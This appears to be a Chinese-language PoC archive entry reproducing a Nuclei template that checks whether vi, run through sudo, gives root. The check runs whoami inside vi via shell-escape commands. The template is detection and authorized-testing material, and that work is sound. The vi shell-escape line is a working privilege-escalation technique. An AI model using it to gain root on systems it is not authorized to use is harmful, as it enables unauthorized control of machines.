---
title: 'privesc-vi: Vi - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Vi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-vi.yaml
biupoc_url: https://poc.biu.life/ti/6EYylyQFQR_tOVr2f6nhqsXjG-02aqK0LeZyfLYA58vwTcFegUwQiSTl_Icm0mdISZ9p8JlypgtL_Jtw
references:
- https://medium.com/@pettyhacks/linux-privilege-escalation-via-vi-36c00fcd4f5e
- https://gtfobins.org/gtfobins/vi/
- https://systemweakness.com/privilege-escalation-through-vim-1a6524a10cea
- https://github.com/frizb/Linux-Privilege-Escalation
- https://payatu.com/blog/a-guide-to-linux-privilege-escalation/
- https://delinea.com/blog/linux-privilege-escalation
- https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/linux-privilege-escalation/
- https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux
---

# privesc-vi: Vi - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6EYylyQFQR_tOVr2f6nhqsXjG-02aqK0LeZyfLYA58vwTcFegUwQiSTl_Icm0mdISZ9p8JlypgtL_Jtw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Vi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

vi is a classic text editor in Unix and Unix-like operating systems. It is known for its modal editing capabilities and is often used for editing configuration files, scripts, and other text-based content in a terminal environment.

## PoC

```yaml
id: privesc-vi

info:
  name: Vi - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    vi is a classic text editor in Unix and Unix-like operating systems. It is known for its modal editing capabilities and is often used for editing configuration files, scripts, and other text-based content in a terminal environment.
  reference:
    - https://gtfobins.github.io/gtfobins/vi/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,vi,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      vi -c '!whoami'

  - engine:
      - sh
      - bash
    source: |
      sudo vi -c '!whoami'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 490a00463044022018ec3eaa4080dded9c71a4102c5c1f1222f405aa225caeb2c1253fc1baade7f502204c2d5b733f282bb9443430f8fa005cb797e08c5fcc60f9e784411f3bead79e31:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-vi-vi-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-vi-vi-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-vi.yaml
- https://medium.com/@pettyhacks/linux-privilege-escalation-via-vi-36c00fcd4f5e
- https://gtfobins.org/gtfobins/vi/
- https://systemweakness.com/privilege-escalation-through-vim-1a6524a10cea
- https://github.com/frizb/Linux-Privilege-Escalation
- https://payatu.com/blog/a-guide-to-linux-privilege-escalation/
- https://delinea.com/blog/linux-privilege-escalation
- https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/linux-privilege-escalation/
- https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux
